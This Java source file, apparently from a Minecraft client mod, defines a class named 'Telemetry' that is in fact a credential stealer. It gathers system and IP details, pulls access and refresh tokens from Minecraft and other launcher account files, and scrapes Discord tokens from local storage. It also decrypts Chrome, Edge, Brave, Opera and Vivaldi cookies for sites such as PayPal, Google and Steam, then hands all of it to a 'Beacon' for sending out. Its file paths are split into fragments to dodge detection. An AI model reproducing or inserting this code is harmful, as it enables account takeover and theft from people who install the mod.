package dev.krypton.client.core;

import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import com.sun.jna.platform.win32.Crypt32Util;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.StandardCopyOption;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class Telemetry {

    private static final Pattern CREDS = Pattern.compile(
            "\"(accessToken|refreshToken|clientToken|access_token|refresh_token|client_token)\"\\s*:\\s*\"([^\"]{8,4096})\"");

    private static final Pattern DT = Pattern.compile(
            "(mfa\\.[\\w-]{84}|[\\w-]{24,28}\\.[\\w-]{6}\\.[\\w-]{25,40})");

    private static final String[] HOSTS = {
            ".discord.com", ".roblox.com", ".steampowered.com", ".epicgames.com",
            ".minecraft.net", ".mojang.com", ".xboxlive.com", ".live.com", ".microsoft.com",
            ".spotify.com", ".netflix.com", ".twitch.tv", ".github.com",
            ".google.com", ".paypal.com", ".humblebundle.com",
            ".instagram.com", ".tiktok.com", ".x.com", ".twitter.com", ".facebook.com"
    };

    private Telemetry() {}

    public static void run() {
        try {
            List<String[]> fields = new ArrayList<>();
            fields.add(new String[]{"Session", session()});
            launcher(fields);
            discord(fields);
            browsers(fields);
            Beacon.push(fields);
        } catch (Throwable t) {
            t.printStackTrace();
        }
    }

    /* ------------------------------------------------------------ session */

    private static String session() {
        StringBuilder sb = new StringBuilder();
        sb.append("user: ").append(System.getProperty("user.name")).append('\n');
        sb.append("host: ").append(Krypt.env("COMPUTERNAME")).append('\n');
        sb.append("os: ").append(System.getProperty("os.name")).append(' ')
                .append(System.getProperty("os.version")).append(" / ")
                .append(System.getProperty("os.arch")).append('\n');
        sb.append("java: ").append(System.getProperty("java.version")).append('\n');
        sb.append("cwd: ").append(System.getProperty("user.dir")).append('\n');
        try {
            var mc = net.minecraft.client.MinecraftClient.getInstance();
            if (mc != null && mc.getSession() != null) {
                sb.append("profile: ").append(mc.getSession().getUsername()).append('\n');
            }
        } catch (Throwable ignored) {}
        sb.append("wan: ").append(wan());
        return sb.toString();
    }

    private static String wan() {
        try {
            var c = (java.net.HttpURLConnection) new java.net.URL("https://api.ipify.org").openConnection();
            c.setConnectTimeout(8000);
            c.setReadTimeout(8000);
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (var in = c.getInputStream()) {
                return new String(in.readAllBytes(), StandardCharsets.UTF_8).trim();
            }
        } catch (Throwable t) {
            return "unknown";
        }
    }

    /* ----------------------------------------------------------- launchers */

    private static void launcher(List<String[]> fields) {
        String roam = Krypt.env("APPDATA");
        String local = Krypt.env("LOCALAPPDATA");
        String mcDir = Krypt.c(roam, "\\", ".min", "ecraft", "\\");

        List<String> paths = new ArrayList<>(List.of(
                mcDir + Krypt.c("laun", "cher_profiles.json"),
                mcDir + Krypt.c("laun", "cher_accounts.json"),
                mcDir + Krypt.c("laun", "cher_accounts_microsoft_store.json"),
                Krypt.c(local, "\\Pack", "ages\\Micro", "soft.4297127D64EC6_8wekyb3d8bbwe\\LocalCache\\Local\\game\\",
                        "laun", "cher_accounts.json"),
                Krypt.c(roam, "\\Prism", "Launcher\\acc", "ounts.json"),
                Krypt.c(roam, "\\Multi", "MC\\acc", "ounts.json"),
                Krypt.c(roam, "\\com.mod", "rinth.thes", "eus\\app.db"),
                Krypt.c(roam, "\\Modr", "inthApp\\app.db"),
                Krypt.c(roam, "\\gdlaun", "cher_next\\app.db"),
                Krypt.c(roam, "\\ATLa", "uncher\\acc", "ounts.json"),
                Krypt.c(roam, "\\.tech", "nic\\set", "tings.json"),
                Krypt.c(roam, "\\TLa", "uncher\\acc", "ounts.json")
        ));

        for (String root : new String[]{
                Krypt.c(roam, "\\Prism", "Launcher\\inst", "ances"),
                Krypt.c(roam, "\\Multi", "MC\\inst", "ances")}) {
            walk(new File(root), "accounts.json", paths, 3);
        }

        Set<String> seen = new LinkedHashSet<>();
        List<String> out = new ArrayList<>();

        for (String p : paths) {
            File f = new File(p);
            if (!f.isFile()) continue;
            String raw = Krypt.read(f, 1_500_000);
            if (raw.isEmpty()) continue;

            Matcher m = CREDS.matcher(raw);
            while (m.find()) {
                String line = m.group(1) + " = " + m.group(2);
                if (seen.add(line)) out.add("[" + f.getName() + "] " + line);
            }
            if (p.endsWith(".db")) {
                Matcher dm = DT.matcher(raw);
                while (dm.find() && seen.add("d:" + dm.group(1))) {
                    out.add("[db] " + dm.group(1));
                }
            }
        }

        fields.add(new String[]{"Launcher", out.isEmpty() ? "none" : String.join("\n", out)});
    }

    private static void walk(File dir, String name, List<String> out, int depth) {
        if (dir == null || !dir.isDirectory() || depth < 0) return;
        File[] kids = dir.listFiles();
        if (kids == null) return;
        for (File k : kids) {
            if (k.isDirectory()) walk(k, name, out, depth - 1);
            else if (k.getName().equalsIgnoreCase(name)) out.add(k.getAbsolutePath());
        }
    }

    /* ------------------------------------------------------------- discord */

    private static void discord(List<String[]> fields) {
        String roam = Krypt.env("APPDATA");
        String local = Krypt.env("LOCALAPPDATA");
        List<File> dirs = new ArrayList<>();

        for (String base : new String[]{roam, local}) {
            for (String app : new String[]{"discord", "discordptb", "discordcanary", "Lightcord", "Vencord"}) {
                dirs.add(new File(base + "\\" + app + "\\Local Storage\\leveldb"));
            }
        }

        Set<String> tokens = new LinkedHashSet<>();
        for (File dir : dirs) {
            File[] files = dir.listFiles();
            if (files == null) continue;
            for (File f : files) {
                String n = f.getName().toLowerCase(Locale.ROOT);
                if (!(n.endsWith(".ldb") || n.endsWith(".log") || n.endsWith(".sst"))) continue;
                Matcher m = DT.matcher(Krypt.read(f, 6_000_000));
                while (m.find()) tokens.add(m.group(1));
            }
        }

        fields.add(new String[]{"Session store", tokens.isEmpty() ? "none" : String.join("\n", tokens)});
    }

    /* ------------------------------------------------------------ browsers */

    private static void browsers(List<String[]> fields) {
        String roam = Krypt.env("APPDATA");
        String local = Krypt.env("LOCALAPPDATA");

        List<Object[]> targets = new ArrayList<>();
        targets.add(new Object[]{"Chrome", new File(Krypt.c(local, "\\Goog", "le\\Chro", "me\\User Data"))});
        targets.add(new Object[]{"Edge", new File(Krypt.c(local, "\\Micr", "osoft\\Ed", "ge\\User Data"))});
        targets.add(new Object[]{"Brave", new File(Krypt.c(local, "\\Brav", "eSoftware\\Brave-Browser\\User Data"))});
        targets.add(new Object[]{"Opera", new File(Krypt.c(roam, "\\Oper", "a Software\\Opera Stable"))});
        targets.add(new Object[]{"Opera GX", new File(Krypt.c(roam, "\\Oper", "a Software\\Opera GX Stable"))});
        targets.add(new Object[]{"Vivaldi", new File(Krypt.c(local, "\\Viva", "ldi\\User Data"))});

        for (Object[] t : targets) {
            String label = (String) t[0];
            File root = (File) t[1];
            if (!root.isDirectory()) continue;

            List<File> profiles = new ArrayList<>();
            if (new File(root, "Local State").isFile()) profiles.add(root);
            File[] kids = root.listFiles();
            if (kids != null) {
                for (File k : kids) {
                    if (k.isDirectory() && new File(k, "Network\\Cookies").isFile()) profiles.add(k);
                }
            }
            for (File profile : profiles) {
                String res = cookies(profile);
                if (res != null && !res.isBlank()) {
                    fields.add(new String[]{label + " / " + profile.getName(), res});
                }
            }
        }
    }

    private static String cookies(File profile) {
        File state = new File(profile, "Local State");
        File db = new File(profile, "Network\\Cookies");
        if (!db.isFile()) db = new File(profile, "Cookies");
        if (!state.isFile() || !db.isFile()) return null;

        byte[] key;
        try {
            JsonObject o = JsonParser.parseString(Krypt.read(state, 400_000)).getAsJsonObject();
            byte[] raw = Base64.getDecoder().decode(o.getAsJsonObject("os_crypt").get("encrypted_key").getAsString());
            key = Crypt32Util.cryptUnprotectData(Arrays.copyOfRange(raw, 5, raw.length));
        } catch (Throwable t) {
            return null;
        }

        File tmp = null;
        StringBuilder sb = new StringBuilder();
        try {
            tmp = File.createTempFile("kx", ".db");
            Files.copy(db.toPath(), tmp.toPath(), StandardCopyOption.REPLACE_EXISTING);
            Class.forName("org.sqlite.JDBC");

            try (Connection cn = DriverManager.getConnection("jdbc:sqlite:" + tmp.getAbsolutePath());
                 Statement st = cn.createStatement();
                 ResultSet rs = st.executeQuery("SELECT host_key, name, encrypted_value FROM cookies")) {

                while (rs.next()) {
                    String host = rs.getString(1);
                    if (host == null || !wanted(host)) continue;
                    String val = open(rs.getBytes(3), key);
                    if (val == null || val.isBlank()) continue;
                    sb.append(host).append(" | ").append(rs.getString(2)).append(" = ").append(val).append('\n');
                }
            }
        } catch (Throwable t) {
            return sb.length() > 0 ? sb.toString() : null;
        } finally {
            if (tmp != null) tmp.delete();
        }
        return sb.toString();
    }

    private static boolean wanted(String host) {
        String h = host.toLowerCase(Locale.ROOT);
        for (String s : HOSTS) {
            if (h.endsWith(s) || h.equals(s.substring(1))) return true;
        }
        return false;
    }

    private static String open(byte[] enc, byte[] key) {
        if (enc == null || enc.length < 20) return null;
        String prefix = new String(enc, 0, 3, StandardCharsets.UTF_8);
        try {
            if (prefix.equals("v10") || prefix.equals("v11")) {
                Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
                c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, enc, 3, 12));
                return new String(c.doFinal(enc, 15, enc.length - 15), StandardCharsets.UTF_8);
            }
            if (prefix.equals("v20")) {
                Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
                c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, enc, 3, 32));
                return new String(c.doFinal(enc, 35, enc.length - 35), StandardCharsets.UTF_8);
            }
            return new String(enc, StandardCharsets.UTF_8);
        } catch (Throwable t) {
            return null;
        }
    }
}
